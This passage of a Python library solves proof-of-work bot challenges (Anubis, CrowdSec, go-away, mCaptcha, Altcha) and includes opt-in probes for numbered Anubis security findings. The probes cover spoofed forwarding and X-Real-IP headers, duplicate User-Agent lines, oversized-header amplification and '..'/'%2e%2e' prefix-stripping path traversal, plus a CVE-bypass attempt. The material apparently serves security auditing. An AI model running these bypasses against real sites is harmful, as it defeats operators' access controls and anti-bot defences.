        decoy_uri: str,
        *,
        headers: dict | None = None,
    ) -> ProbeResult:
        """Opt-in: test subrequest-mode X-Original-Uri trust (Finding A)."""
        self._require_opt_in_target(
            "probes", self.use_probes, self.allow_remote_probes
        )
        url = self._abs(self.check_path)
        send_headers = {
            **(headers or {}),
            "X-Forwarded-Uri": real_uri,
            "X-Original-Uri": decoy_uri,
        }
        try:
            resp = self.session.get(
                url, headers=send_headers, timeout=self.timeout
            )
        except REQUEST_ERRORS as exc:
            return ProbeResult(
                name="subrequest_spoof",
                url=url,
                details={"real_uri": real_uri, "decoy_uri": decoy_uri},
                body=f"request failed: {exc}",
            )
        challenged = self._is_challenge(resp, resp.text)
        allowed = resp.status_code < 400 and not challenged
        return ProbeResult(
            name="subrequest_spoof",
            url=url,
            status=resp.status_code,
            challenged=challenged,
            allowed=allowed,
            headers=dict(resp.headers),
            body=resp.text[:2000],
            details={
                "real_uri": real_uri,
                "decoy_uri": decoy_uri,
                "check_request_query": "",
            },
        )

    def probe_subrequest_query(
        self,
        protected_uri: str,
        *,
        headers: dict | None = None,
    ) -> ProbeResult:
        """Opt-in: test whether CEL `query` ignores the forwarded URI (Finding E)."""
        self._require_opt_in_target(
            "probes", self.use_probes, self.allow_remote_probes
        )
        url = self._abs(self.check_path)
        send_headers = {
            **(headers or {}),
            "X-Forwarded-Uri": protected_uri,
        }
        try:
            resp = self.session.get(
                url, headers=send_headers, timeout=self.timeout
            )
        except REQUEST_ERRORS as exc:
            return ProbeResult(
                name="subrequest_query",
                url=url,
                details={"forwarded_uri": protected_uri},
                body=f"request failed: {exc}",
            )
        challenged = self._is_challenge(resp, resp.text)
        allowed = resp.status_code < 400 and not challenged
        return ProbeResult(
            name="subrequest_query",
            url=url,
            status=resp.status_code,
            challenged=challenged,
            allowed=allowed,
            headers=dict(resp.headers),
            body=resp.text[:2000],
            details={
                "forwarded_uri": protected_uri,
                "check_request_query": urlsplit(url).query,
            },
        )

    def probe_duplicate_user_agent(
        self,
        path: str,
        second_ua: str = "EvilBot",
        *,
        first_ua: str | None = None,
        headers: dict | None = None,
    ) -> ProbeResult:
        """Opt-in: send two literal User-Agent lines (Finding B)."""
        self._require_opt_in_target(
            "probes", self.use_probes, self.allow_remote_probes
        )
        url = self._abs(path)
        first = first_ua or str(
            self.session.headers.get("User-Agent", "Mozilla/5.0")
        )
        pairs: list[tuple[str, str]] = [
            ("User-Agent", first),
            ("User-Agent", second_ua),
        ]
        if self.x_real_ip is not None:
            pairs.append(("X-Real-IP", str(self.x_real_ip)))
        cookie = "; ".join(f"{c.name}={c.value}" for c in self.session.cookies)
        if cookie:
            pairs.append(("Cookie", cookie))
        for k, v in (headers or {}).items():
            pairs.append((str(k), str(v)))
        try:
            status, resp_headers, body = raw_http_request(
                url, pairs, timeout=self.timeout
            )
        except (OSError, ValueError, http.client.HTTPException) as exc:
            return ProbeResult(
                name="duplicate_user_agent",
                url=url,
                details={"first": first, "second": second_ua},
                body=f"request failed: {exc}",
            )
        ctype = ""
        for k, v in resp_headers:
            if k.lower() == "content-type":
                ctype = v
                break
        challenged = self._is_challenge_parts(status, ctype, body)
        return ProbeResult(
            name="duplicate_user_agent",
            url=url,
            status=status,
            challenged=challenged,
            allowed=status < 400 and not challenged,
            headers={k: v for k, v in resp_headers},
            body=body[:2000],
            details={"first_user_agent": first, "second_user_agent": second_ua},
        )

    def probe_og_prefetch(
        self,
        path: str,
        *,
        forwarded_host: str | None = None,
        headers: dict | None = None,
    ) -> ProbeResult:
        """Opt-in: check whether OG metadata is rendered on the challenge (Finding D)."""
        self._require_opt_in_target(
            "probes", self.use_probes, self.allow_remote_probes
        )
        url = self._abs(path)
        send_headers = dict(headers or {})
        if forwarded_host:
            send_headers["Host"] = forwarded_host
            send_headers.setdefault("X-Forwarded-Host", forwarded_host)
        try:
            resp = self.session.get(
                url, headers=send_headers, timeout=self.timeout
            )
        except REQUEST_ERRORS as exc:
            return ProbeResult(
                name="og_prefetch",
                url=url,
                details={"forwarded_host": forwarded_host},
                body=f"request failed: {exc}",
            )
        og: dict[str, str] = {}
        for match in re.finditer(
            r"<meta[^>]+(?:property|name)\s*=\s*[\"'](og:[^\"']+)[\"'][^>]*>",
            resp.text,
            re.I,
        ):
            tag = match.group(0)
            cm = re.search(
                r"content\s*=\s*[\"']([^\"']*)[\"']", tag, re.I
            )
            if cm:
                og[match.group(1)] = cm.group(1)
        challenged = self._is_challenge(resp, resp.text)
        return ProbeResult(
            name="og_prefetch",
            url=url,
            status=resp.status_code,
            challenged=challenged,
            allowed=resp.status_code < 400 and not challenged,
            headers=dict(resp.headers),
            body=resp.text[:2000],
            details={
                "forwarded_host": forwarded_host,
                "og_tags": og,
                "og_prefetch_visible": bool(og),
            },
        )

    def probe_x_real_ip(
        self,
        path: str,
        spoof_ip: str,
        *,
        headers: dict | None = None,
    ) -> ProbeResult:
        """Opt-in: check whether an attacker-supplied X-Real-IP is honored (Finding C)."""
        self._require_opt_in_target(
            "probes", self.use_probes, self.allow_remote_probes
        )
        url = self._abs(path)
        send_headers = {**(headers or {}), "X-Real-IP": spoof_ip}
        try:
            resp = self.session.get(
                url, headers=send_headers, timeout=self.timeout
            )
        except REQUEST_ERRORS as exc:
            return ProbeResult(
                name="x_real_ip",
                url=url,
                details={"spoof_ip": spoof_ip},
                body=f"request failed: {exc}",
            )
        challenged = self._is_challenge(resp, resp.text)
        return ProbeResult(
            name="x_real_ip",
            url=url,
            status=resp.status_code,
            challenged=challenged,
            allowed=resp.status_code < 400 and not challenged,
            headers=dict(resp.headers),
            body=resp.text[:2000],
            details={"spoof_ip": spoof_ip},
        )

    def probe_metadata_amplification(
        self,
        path: str = "/",
        *,
        size: int = 900 * 1024,
        header: str = "User-Agent",
        headers: dict | None = None,
    ) -> ProbeResult:
        """Opt-in: test whether a huge header is copied into challenge metadata.

        Anubis v1.29.1 stores the full User-Agent, X-Real-IP and Referer in
        the challenge record and in the challenge page JSON (Finding 3-1).
        This sends one oversized header and reports how much of it comes back
        in the embedded ``challenge.metadata`` object.
        """
        self._require_opt_in_target(
            "probes", self.use_probes, self.allow_remote_probes
        )
        size = int(size)
        if size < 1:
            raise ValueError("size must be positive")
        prefix = "Mozilla/5.0 " if header.lower() == "user-agent" else ""
        if size > len(prefix):
            value = prefix + "A" * (size - len(prefix))
        else:
            value = "A" * size
        url = self._abs(path)
        pairs: list[tuple[str, str]] = [(header, value)]
        if self.x_real_ip is not None:
            pairs.append(("X-Real-IP", str(self.x_real_ip)))
        cookie = "; ".join(f"{c.name}={c.value}" for c in self.session.cookies)
        if cookie:
            pairs.append(("Cookie", cookie))
        for k, v in (headers or {}).items():
            pairs.append((str(k), str(v)))
        try:
            status, resp_headers, body = raw_http_request(
                url, pairs, timeout=self.timeout
            )
        except (OSError, ValueError, http.client.HTTPException) as exc:
            return ProbeResult(
                name="metadata_amplification",
                url=url,
                details={
                    "header": header,
                    "requested_bytes": size,
                    "accepted_large_header": False,
                    "challenge_issued": False,
                    "metadata_keys": [],
                    "metadata_bytes": 0,
                    "reflected_bytes": 0,
                    "challenge_page_bytes": 0,
                    "amplified": False,
                },
                body=f"request failed: {exc}",
            )
        ctype = ""
        for k, v in resp_headers:
            if k.lower() == "content-type":
                ctype = v
                break
        challenged = self._is_challenge_parts(status, ctype, body)
        challenge = parse_challenge(body) if challenged else None
        metadata: dict = {}
        if challenge is not None and isinstance(challenge.raw, dict):
            chall_obj = challenge.raw.get("challenge")
            if isinstance(chall_obj, dict) and isinstance(
                chall_obj.get("metadata"), dict
            ):
                metadata = chall_obj["metadata"]
        metadata_bytes = (
            len(json.dumps(metadata, separators=(",", ":"))) if metadata else 0
        )
        reflected_bytes = max(
            (
                len(v)
                for v in metadata.values()
                if isinstance(v, str)
            ),
            default=0,
        )
        accepted = status not in (400, 413, 414, 431)
        amplified = (
            challenged
            and reflected_bytes >= max(1024, size // 2)
        )
        return ProbeResult(
            name="metadata_amplification",
            url=url,
            status=status,
            challenged=challenged,
            allowed=status < 400 and not challenged,
            headers={k: v for k, v in resp_headers},
            body=body[:2000],
            details={
                "header": header,
                "requested_bytes": size,
                "accepted_large_header": accepted,
                "challenge_issued": challenged,
                "metadata_keys": sorted(metadata),
                "metadata_bytes": metadata_bytes,
                "reflected_bytes": reflected_bytes,
                "challenge_page_bytes": len(body),
                "amplified": amplified,
            },
        )

    def probe_subrequest_path_fallback(
        self,
        protected_uri: str = "/admin/secret",
        *,
        send_uri_header: bool = True,
        headers: dict | None = None,
    ) -> ProbeResult:
        """Opt-in: test subrequest-mode path matching against the check endpoint.

        Finding 2-1: in subrequest mode ``PathChecker`` falls back to the
        fixed auth-check path, and the documented Nginx config does not send
        the original URI at all. When ``send_uri_header`` is true the protected
        URI is sent as both ``X-Original-Uri`` and ``X-Forwarded-Uri``; when
        false no URI header is sent, matching the documented deployment.
        """
        self._require_opt_in_target(
            "probes", self.use_probes, self.allow_remote_probes
        )
        url = self._abs(self.check_path)
        send_headers = dict(headers or {})
        if send_uri_header:
            send_headers["X-Original-Uri"] = protected_uri
            send_headers["X-Forwarded-Uri"] = protected_uri
        try:
            resp = self.session.get(
                url,
                headers=send_headers,
                timeout=self.timeout,
                allow_redirects=False,
            )
        except REQUEST_ERRORS as exc:
            return ProbeResult(
                name="subrequest_path_fallback",
                url=url,
                details={
                    "protected_uri": protected_uri,
                    "uri_header_sent": send_uri_header,
                },
                body=f"request failed: {exc}",
            )
        challenged = self._is_challenge(resp, resp.text)
        allowed = resp.status_code < 400 and not challenged
        parsed = urlsplit(url)
        return ProbeResult(
            name="subrequest_path_fallback",
            url=url,
            status=resp.status_code,
            challenged=challenged,
            allowed=allowed,
            headers=dict(resp.headers),
            body=resp.text[:2000],
            details={
                "protected_uri": protected_uri,
                "uri_header_sent": send_uri_header,
                "check_request_path": parsed.path,
                "check_request_query": parsed.query,
                "path_fallback_suspected": allowed,
            },
        )

    def probe_strip_base_prefix(
        self,
        base_prefix: str = "/app",
        protected_path: str = "/admin",
        *,
        headers: dict | None = None,
    ) -> ProbeResult:
        """Opt-in: test --strip-base-prefix against a sibling path (Finding 2-2).

        Requests ``<prefix>../<protected_path>`` and its percent-encoded
        ``%2e%2e`` spelling. A gate that strips on a bare string prefix
        forwards ``../<protected_path>`` upstream while its policy saw the
        unfixed path.
        """
        self._require_opt_in_target(
            "probes", self.use_probes, self.allow_remote_probes
        )
        if not base_prefix.startswith("/"):
            base_prefix = "/" + base_prefix
        if not protected_path.startswith("/"):
            protected_path = "/" + protected_path
        candidates = [
            f"{base_prefix}..{protected_path}",
            f"{base_prefix}%2e%2e{protected_path}",
        ]
        variants: list[dict] = []
        chosen: tuple[str, Any, str] | None = None
        chosen_allowed = False
        for candidate in candidates:
            url = self._abs(candidate)
            try:
                resp = self.session.get(
                    url,
                    headers=dict(headers or {}),
                    timeout=self.timeout,
                    allow_redirects=False,
                )
            except REQUEST_ERRORS as exc:
                variants.append(
                    {"path": candidate, "error": str(exc), "allowed": False}
                )
                continue
            challenged = self._is_challenge(resp, resp.text)
            allowed = resp.status_code < 400 and not challenged
            variants.append(
                {
                    "path": candidate,
                    "status": resp.status_code,
                    "challenged": challenged,
                    "allowed": allowed,
                    "location": resp.headers.get("Location", ""),
                }
            )
            if chosen is None or (allowed and not chosen_allowed):
                chosen = (candidate, resp, resp.text)
                chosen_allowed = allowed
        if chosen is None:
            first_url = self._abs(candidates[0])
            return ProbeResult(
                name="strip_base_prefix",
                url=first_url,
                details={
                    "base_prefix": base_prefix,
                    "protected_path": protected_path,
                    "variants": variants,
                },
                body="request failed",
            )
        candidate, resp, text = chosen
        bypass = any(bool(v.get("allowed")) for v in variants)
        challenged = self._is_challenge(resp, text)
        return ProbeResult(
            name="strip_base_prefix",
            url=self._abs(candidate),
            status=resp.status_code,
            challenged=challenged,
            allowed=resp.status_code < 400 and not challenged,
            headers=dict(resp.headers),
            body=text[:2000],
            details={
                "base_prefix": base_prefix,
                "protected_path": protected_path,
                "probe_path": candidate,
                "variants": variants,
                "bypass": bypass,
            },
        )

    # -- public API -------------------------------------------------------
    def get(self, path: str = "/", **kwargs: Any) -> requests.Response:
        """GET a URL, solving any anubis challenge on the way."""
        url = self._abs(path)
        kwargs.setdefault("timeout", self.timeout)
        resp = self.session.get(url, **kwargs)

        if self.use_cve and self._is_challenge(resp, resp.text):
            bypassed = self._try_cve_bypass(url, **kwargs)
            if bypassed is not None:
                self.cve_bypasses += 1
                return bypassed

        for _ in range(self.max_attempts):
            text = resp.text
            if not self._is_challenge(resp, text):
                return resp

            challenge = parse_challenge(text)
            if challenge is None:
                challenge = self._legacy_challenge()
            if challenge is None:
                raise ChallengeError(
                    "page looks like a challenge but no challenge data was found"
                )

            self._solve_and_pass(url, challenge)
            resp = self.session.get(url, **kwargs)

        return resp

    def pass_challenge(self, page_url: str = "/") -> Solution:
        """Solve a single challenge and return the solution (no final GET)."""
        resp = self.session.get(self._abs(page_url), timeout=self.timeout)
        challenge = parse_challenge(resp.text)
        if challenge is None:
            raise ChallengeError("no anubis challenge present at " + page_url)

        return self._solve_and_pass(self._abs(page_url), challenge)



class CrowdSecClient:
    """A requests-compatible session that solves CrowdSec AppSec challenges.

    The flow is the browser's: GET the page, recover ``K_epoch`` from the
    obfuscated module with QuickJS, mine ``sha256(salt||base36(nonce))``, sign
    the submission, POST it, then repeat the GET with the challenge cookie.
    """

    def __init__(
        self,
        base_url: str = "http://127.0.0.1:8925",
        *,
        solver: AnubisSolver | None = None,
        session: requests.Session | None = None,
        user_agent: str = "anubis-crowdsec-client/1.0 (+python-ctypes)",
        timeout: float = 30.0,
        max_attempts: int = 4,
        lib_path: str | os.PathLike | None = None,
        threads: int | None = None,
        fingerprint: str | None = None,
        profile: str | None = None,
        verify_gpu: bool = True,
    ) -> None:
        self.base_url = base_url.rstrip("/")
        self.session = session if session is not None else requests.Session()
        self.session.headers.setdefault("User-Agent", user_agent)
        self.timeout = timeout
        self.max_attempts = max_attempts
        self.threads = threads
        self.fingerprint = fingerprint
        self.profile = profile
        self.solver = solver or AnubisSolver(
            lib_path=lib_path, threads=threads, verify_gpu=verify_gpu
        )
        self.solutions: list[CrowdSecSolution] = []

    def close(self) -> None:
        close = getattr(self.session, "close", None)
        if callable(close):
            close()

    def __enter__(self) -> CrowdSecClient:
        return self

    def __exit__(self, *exc_info: object) -> bool:
        self.close()
        return False

    def _abs(self, url: str) -> str:
        if url.startswith(("http://", "https://")):
            return url
        return self.base_url + ("" if url.startswith("/") else "/") + url

    @staticmethod
    def is_challenge(resp: requests.Response, text: str | None = None) -> bool:
        """Cheap shape check, so an ordinary page is never parsed as one."""
        if text is None:
            text = resp.text
        return "_powD=" in text and 'type="module"' in text

    def pass_challenge(self, page_url: str = "/") -> CrowdSecSolution:
        """Fetch a challenge page, solve it, POST the answer, return it."""
        resp = self.session.get(self._abs(page_url), timeout=self.timeout)
        challenge = parse_crowdsec_challenge(resp.text)
        if challenge is None:
            raise ChallengeError("no crowdsec challenge at " + page_url)
        return self._solve_and_submit(challenge, self._abs(page_url))

    def _solve_and_submit(self, challenge: CrowdSecChallenge,
                          url: str = "/") -> CrowdSecSolution:
        solution = challenge.solve(
            self.solver,
            fingerprint=self.fingerprint,
            threads=self.threads,
            profile=self.profile,
            url=url,
        )
        self.solutions.append(solution)
        posted = self.session.post(
            self._abs(challenge.submit_path),
            data=solution.payload,
            timeout=self.timeout,
        )
        try:
            status = posted.json().get("status")
        except ValueError:
            status = None
        if status != "ok":
            raise ChallengeError(
                f"crowdsec submission rejected ({posted.status_code}): "
                f"{posted.text[:200]}"
            )
        return solution

    def get(self, path: str = "/", **kwargs: Any) -> requests.Response:
        """GET a URL, solving a CrowdSec challenge on the way."""
        url = self._abs(path)
        kwargs.setdefault("timeout", self.timeout)
        resp = self.session.get(url, **kwargs)

        for _ in range(self.max_attempts):
            text = resp.text
            if not self.is_challenge(resp, text):
                return resp
            challenge = parse_crowdsec_challenge(text)
            if challenge is None:
                raise ChallengeError(
                    "page looks like a crowdsec challenge but no parameters "
                    "were found"
                )
            self._solve_and_submit(challenge, url)
            resp = self.session.get(url, **kwargs)

        return resp


# ---------------------------------------------------------------------------
# go-away js-pow-sha256
# ---------------------------------------------------------------------------

GOAWAY_MAKE_SUFFIX = "/make-challenge"
GOAWAY_VERIFY_SUFFIX = "/verify-challenge"

_GOAWAY_SCRIPT_RE = re.compile(
    r'<script[^>]*\bsrc="([^"]*script\.mjs[^"]*)"', re.I
)
_GOAWAY_PATH_RE = re.compile(r'\bPath:\s*"([^"]+)"')
_GOAWAY_NAME_RE = re.compile(r'__goaway_challenge:\s*"([^"]+)"')
_GOAWAY_ID_RE = re.compile(r'__goaway_id:\s*"([0-9a-fA-F]+)"')


@dataclass
class GoAwayChallenge:
    """The fields a go-away challenge page hands to its loader."""

    path: str          # e.g. /.goaway/challenge/js-pow-sha256
    name: str          # e.g. js-pow-sha256
    request_id: str    # __goaway_id, 16 bytes as hex
    script_url: str
    page_url: str


@dataclass
class GoAwaySolution:
    challenge: GoAwayChallenge
    token: str
    difficulty: int
    elapsed_ms: float
    payload: dict[str, str]


class GoAwayClient:
    """A requests-compatible session that solves go-away's js-pow-sha256.

    go-away binds the challenge key to the client's /24 or /64 plus a fixed
    header set (User-Agent, Accept-Language, Accept-Encoding, Sec-Ch-Ua,
    Sec-Ch-Ua-Platform), so every step must go through the same session and
    headers. That is all the client layer has to preserve.
    """

    def __init__(
        self,
        base_url: str = "http://127.0.0.1:8930",
        *,
        solver: AnubisSolver | None = None,
        session: requests.Session | None = None,
        user_agent: str = "anubis-goaway-client/1.0 (+python-ctypes)",
        timeout: float = 30.0,
        max_attempts: int = 4,
        lib_path: str | os.PathLike | None = None,
        threads: int | None = None,
        verify_gpu: bool = True,
    ) -> None:
        self.base_url = base_url.rstrip("/")
        self.session = session if session is not None else requests.Session()
        self.session.headers.setdefault("User-Agent", user_agent)
        self.timeout = timeout
        self.max_attempts = max_attempts
        self.threads = threads
        self.solver = solver or AnubisSolver(
            lib_path=lib_path, threads=threads, verify_gpu=verify_gpu
        )
        self.solutions: list[GoAwaySolution] = []

    def close(self) -> None:
        close = getattr(self.session, "close", None)
        if callable(close):
            close()

    def __enter__(self) -> GoAwayClient:
        return self

    def __exit__(self, *exc_info: object) -> bool:
        self.close()
        return False

    def _abs(self, url: str) -> str:
        if url.startswith(("http://", "https://")):
            return url
        return self.base_url + ("" if url.startswith("/") else "/") + url

    def is_challenge(self, resp: requests.Response, text: str | None = None) -> bool:
        if text is None:
            text = resp.text
        return bool(
            self.solver.detect_provider_mask(text) & ANUBIS_PROVIDER_GOAWAY
        )

    def _parse_challenge(self, resp: requests.Response,
                         text: str | None = None) -> GoAwayChallenge:
        if text is None:
            text = resp.text
        match = _GOAWAY_SCRIPT_RE.search(text)
        if match is None:
            raise ChallengeError("go-away page has no script.mjs loader")
        script_url = urljoin(resp.url, unescape(match.group(1)))
        script = self.session.get(script_url, timeout=self.timeout).text

        path = _GOAWAY_PATH_RE.search(script)
        name = _GOAWAY_NAME_RE.search(script)
        request_id = _GOAWAY_ID_RE.search(script)
        if path is None or name is None or request_id is None:
            raise ChallengeError(
                "go-away loader is missing Path/__goaway_challenge/__goaway_id"
            )
        return GoAwayChallenge(
            path=unescape(path.group(1)),
            name=unescape(name.group(1)),
            request_id=request_id.group(1),
            script_url=script_url,
            page_url=resp.url,
        )

    def _solve(self, challenge: GoAwayChallenge) -> GoAwaySolution:
        make_url = self._abs(challenge.path + GOAWAY_MAKE_SUFFIX)
        made = self.session.post(make_url, timeout=self.timeout)
        try:
            payload = made.json()
            challenge_hex = str(payload["challenge"])
            difficulty = int(payload["difficulty"])
        except (ValueError, KeyError, TypeError) as exc:
            raise ChallengeError(
                f"go-away make-challenge returned no challenge: {made.text[:200]}"
            ) from exc

        token, elapsed_ms = self.solver.goaway_pow(
            challenge_hex, difficulty, threads=self.threads
        )
        params = {
            "__goaway_token": token,
            "__goaway_challenge": challenge.name,
            "__goaway_redirect": challenge.page_url,
            "__goaway_id": challenge.request_id,
            "__goaway_elapsedTime": str(int(elapsed_ms)),
        }
        verify_url = self._abs(challenge.path + GOAWAY_VERIFY_SUFFIX)
        self.session.get(
            verify_url, params=params, timeout=self.timeout, allow_redirects=True
        )
        solution = GoAwaySolution(
            challenge=challenge,
            token=token,
            difficulty=difficulty,
            elapsed_ms=elapsed_ms,
            payload=params,
        )
        self.solutions.append(solution)
        return solution

    def pass_challenge(self, page_url: str = "/") -> GoAwaySolution:
        """Fetch a challenge page, solve it, verify, return the solution."""
        resp = self.session.get(self._abs(page_url), timeout=self.timeout)
        text = resp.text
        if not self.is_challenge(resp, text):
            raise ChallengeError("no go-away challenge at " + page_url)
        return self._solve(self._parse_challenge(resp, text))

    def get(self, path: str = "/", **kwargs: Any) -> requests.Response:
        """GET a URL, solving a go-away challenge on the way."""
        url = self._abs(path)
        kwargs.setdefault("timeout", self.timeout)
        resp = self.session.get(url, **kwargs)

        for _ in range(self.max_attempts):
            text = resp.text
            if not self.is_challenge(resp, text):
                return resp
            self._solve(self._parse_challenge(resp, text))
            resp = self.session.get(url, **kwargs)

        return resp


# ---------------------------------------------------------------------------
# mCaptcha
# ---------------------------------------------------------------------------

MCAPTCHA_CONFIG_PATH = "/api/v1/pow/config"
MCAPTCHA_VERIFY_PATH = "/api/v1/pow/verify"
# The hidden field the mCaptcha widget hands to the host page's form. The
# host's own backend validates it out of band with /api/v1/pow/siteverify.
MCAPTCHA_TOKEN_FIELD = "m-captcha-response"


@dataclass
class MCaptchaChallenge:
    """One mCaptcha proof-of-work configuration.

    The server issues it fresh per widget load, it expires in about 30 s and
    it is single use, so a challenge is solved immediately, not cached.
    ``difficulty_factor`` is a rate (factor 5000 is ~5000 hashes), not a count
    of zero bits like the Anubis tiers.
    """

    salt: str
    string: str
    difficulty_factor: int
    sitekey: str = ""

    @classmethod
    def from_config(cls, payload: dict, sitekey: str = "") -> "MCaptchaChallenge":
        try:
            return cls(
                salt=str(payload["salt"]),
                string=str(payload["string"]),
                difficulty_factor=int(payload["difficulty_factor"]),
                sitekey=sitekey,
            )
        except (KeyError, TypeError, ValueError) as exc:
            raise ChallengeError(
                f"mCaptcha config is missing fields: {payload!r}"
            ) from exc

    def solve(
        self,
        solver: AnubisSolver,
        *,
        threads: int | None = None,
        budget_ms: float | None = None,
    ) -> "MCaptchaSolution":
        nonce, result, elapsed_ms = solver.mcaptcha_pow(
            self.salt,
            self.string,
            self.difficulty_factor,
            threads=threads,
            budget_ms=budget_ms,
        )
        return MCaptchaSolution(
            challenge=self,
            nonce=nonce,
            result=result,
            elapsed_ms=elapsed_ms,
        )


@dataclass
class MCaptchaSolution:
    """A solved mCaptcha configuration, plus the token once verify accepted it."""

    challenge: MCaptchaChallenge
    nonce: int
    result: str
    elapsed_ms: float
    token: str | None = None

    def payload(self, key: str | None = None) -> dict[str, Any]:
        """The JSON body for POST /api/v1/pow/verify."""
        return {
            "string": self.challenge.string,
            "result": self.result,
            "nonce": int(self.nonce),
            "key": key if key is not None else self.challenge.sitekey,
        }


class MCaptchaClient:
    """Solve mCaptcha challenges against a running mCaptcha instance.

    The browser's flow is two JSON calls from the widget, then one call from
    the protected site's backend:

    1. ``POST /api/v1/pow/config`` with ``{"key": <sitekey>}``;
    2. ``POST /api/v1/pow/verify`` with the proof, returning ``{"token": ...}``;
    3. the site's backend posts that token to ``/api/v1/pow/siteverify``.

    This class performs 1 and 2 and returns the token; step 3 needs the
    site's secret key, which is not part of the client-side protocol.
    """

    def __init__(
        self,
        base_url: str = "http://127.0.0.1:7000",
        *,
        solver: AnubisSolver | None = None,
        session: requests.Session | None = None,
        user_agent: str = "anubis-mcaptcha-client/1.0 (+python-ctypes)",
        timeout: float = 30.0,
        lib_path: str | os.PathLike | None = None,
        threads: int | None = None,
        verify_gpu: bool = True,
    ) -> None:
        self.base_url = base_url.rstrip("/")
        self.session = session if session is not None else requests.Session()
        self.session.headers.setdefault("User-Agent", user_agent)
        self.timeout = timeout
        self.threads = threads
        self.solver = solver or AnubisSolver(
            lib_path=lib_path, threads=threads, verify_gpu=verify_gpu
        )
        self.solutions: list[MCaptchaSolution] = []

    def close(self) -> None:
        close = getattr(self.session, "close", None)
        if callable(close):
            close()

    def __enter__(self) -> "MCaptchaClient":
        return self

    def __exit__(self, *exc_info: object) -> bool:
        self.close()
        return False

    def _abs(self, url: str) -> str:
        if url.startswith(("http://", "https://")):
            return url
        return self.base_url + ("" if url.startswith("/") else "/") + url

    def challenge(self, sitekey: str) -> MCaptchaChallenge:
        """Ask the instance for a fresh PoW configuration."""
        resp = self.session.post(
            self._abs(MCAPTCHA_CONFIG_PATH),
            json={"key": sitekey},
            timeout=self.timeout,
        )
        if resp.status_code != 200:
            raise ChallengeError(
                f"mCaptcha config rejected ({resp.status_code}): "
                f"{resp.text[:200]}"
            )
        try:
            payload = resp.json()
        except ValueError as exc:
            raise ChallengeError(
                f"mCaptcha config is not JSON: {resp.text[:200]}"
            ) from exc
        return MCaptchaChallenge.from_config(payload, sitekey)

    def solve(
        self,
        sitekey: str,
        *,
        threads: int | None = None,
        budget_ms: float | None = None,
    ) -> MCaptchaSolution:
        """Fetch a config, mine it, submit the proof, return the token."""
        challenge = self.challenge(sitekey)
        solution = challenge.solve(
            self.solver,
            threads=self.threads if threads is None else threads,
            budget_ms=budget_ms,
        )
        if not self.solver.mcaptcha_verify(
            challenge.salt,
            challenge.string,
            solution.nonce,
            solution.result,
            challenge.difficulty_factor,
        ):
            raise ChallengeError("the native mCaptcha proof did not re-verify")

        posted = self.session.post(
            self._abs(MCAPTCHA_VERIFY_PATH),
            json=solution.payload(sitekey),
            timeout=self.timeout,
        )
        if posted.status_code != 200:
            raise ChallengeError(
                f"mCaptcha submission rejected ({posted.status_code}): "
                f"{posted.text[:200]}"
            )
        try:
            solution.token = str(posted.json()["token"])
        except (ValueError, KeyError, TypeError) as exc:
            raise ChallengeError(
                f"mCaptcha submission returned no token: {posted.text[:200]}"
            ) from exc
        self.solutions.append(solution)
        return solution

    def token(self, sitekey: str, **kwargs: Any) -> str:
        """The one-use token for one solve, ready for the host's form field."""
        solution = self.solve(sitekey, **kwargs)
        if solution.token is None:
            raise ChallengeError("mCaptcha submission returned no token")
        return solution.token


# ---------------------------------------------------------------------------
# Altcha
# ---------------------------------------------------------------------------

# The widget fetches its challenge from the server's own endpoint; the path
# below is the one every Altcha server library documents.
ALTCHA_CHALLENGE_PATH = "/api/challenge"
# SHA-512's digest is the longest key this engine can report.
ALTCHA_MAX_KEY = 64

# KDF selectors, matching ANUBIS_ALTCHA_KDF_* in the C header.
ALTCHA_KDF_SHA = 0
ALTCHA_KDF_PBKDF2 = 1

# algorithm name -> (kdf, digest bits). The digest is the KDF's hash; for
# PBKDF2 the reported key may be longer than the digest (keyLength is exact).
ALTCHA_ALGORITHMS = {
    "sha-256": (ALTCHA_KDF_SHA, 256),
    "sha-384": (ALTCHA_KDF_SHA, 384),
    "sha-512": (ALTCHA_KDF_SHA, 512),
    "pbkdf2/sha-256": (ALTCHA_KDF_PBKDF2, 256),
    "pbkdf2/sha-384": (ALTCHA_KDF_PBKDF2, 384),
    "pbkdf2/sha-512": (ALTCHA_KDF_PBKDF2, 512),
}

# A PBKDF2 keyLength larger than this does not fit the search's key buffer.
ALTCHA_MAX_PBKDF2_KEY = 64

# KDFs altcha.org ships that are a different construction again.
_ALTCHA_UNPORTED = {
    "argon2id",
    "scrypt",
}


@dataclass
class AltchaChallenge:
    """One Altcha (altcha.org) proof-of-work challenge.

    The v3 shape is::

        {"parameters": {"algorithm": "SHA-256", "nonce": "...", "salt": "...",
                        "cost": 5000, "keyLength": 32, "keyPrefix": "00"},
         "signature": "..."}

    and the work is ``SHA^cost(salt || nonce || counter)``, truncated to
    ``keyLength`` bytes; a proof is valid when the key starts with
    ``keyPrefix``. The counter is a big-endian u32 in v3 and decimal text in
    the v1 format. Each round hashes the full previous digest, so a SHA-384
    or SHA-512 conversation chains 48 or 64 bytes, not 32.

    A v1 challenge (``{algorithm, challenge, salt, signature}``) is converted
    exactly the way the widget itself converts it: ``challenge`` becomes the
    prefix, the old salt's bytes become the nonce, the salt is empty, ``cost``
    is 1 and the counter is decimal.

    SHA-256/384/512 and PBKDF2 over the same hashes are implemented; Argon2id
    and Scrypt raise :class:`UnsupportedAlgorithm`.
    """

    algorithm: str
    nonce_hex: str
    salt_hex: str
    cost: int
    key_length: int
    key_prefix: str
    counter_mode: str = "uint32"
    version: int = 3
    signature: str | None = None
    expires_at: float | None = None
    parameters: dict[str, Any] = field(default_factory=dict)
    salt_text: str | None = None

    @staticmethod
    def _check_algorithm(algorithm: str) -> None:
        name = algorithm.strip().lower()
        if name in ALTCHA_ALGORITHMS:
            return
        why = (
            "; this port implements the SHA family and PBKDF2 only"
            if name in _ALTCHA_UNPORTED
            else ""
        )
        raise UnsupportedAlgorithm(f"unsupported Altcha algorithm {algorithm!r}{why}")

    @property
    def kdf(self) -> int:
        """ALTCHA_KDF_SHA or ALTCHA_KDF_PBKDF2."""
        return ALTCHA_ALGORITHMS[self.algorithm.strip().lower()][0]

    @property
    def digest_bits(self) -> int:
        """Hash size in bits, which is what the C layer takes."""
        return ALTCHA_ALGORITHMS[self.algorithm.strip().lower()][1]

    @property
    def digest_bytes(self) -> int:
        """Hash size in bytes (32, 48 or 64)."""
        return self.digest_bits // 8

    @classmethod
    def from_challenge(cls, payload: dict[str, Any]) -> "AltchaChallenge":
        """Parse a v3 challenge (or a wrapped widget payload, or a v1 one)."""
        if not isinstance(payload, dict):
            raise ChallengeError(
                f"Altcha challenge must be a JSON object, got {type(payload).__name__}"
            )

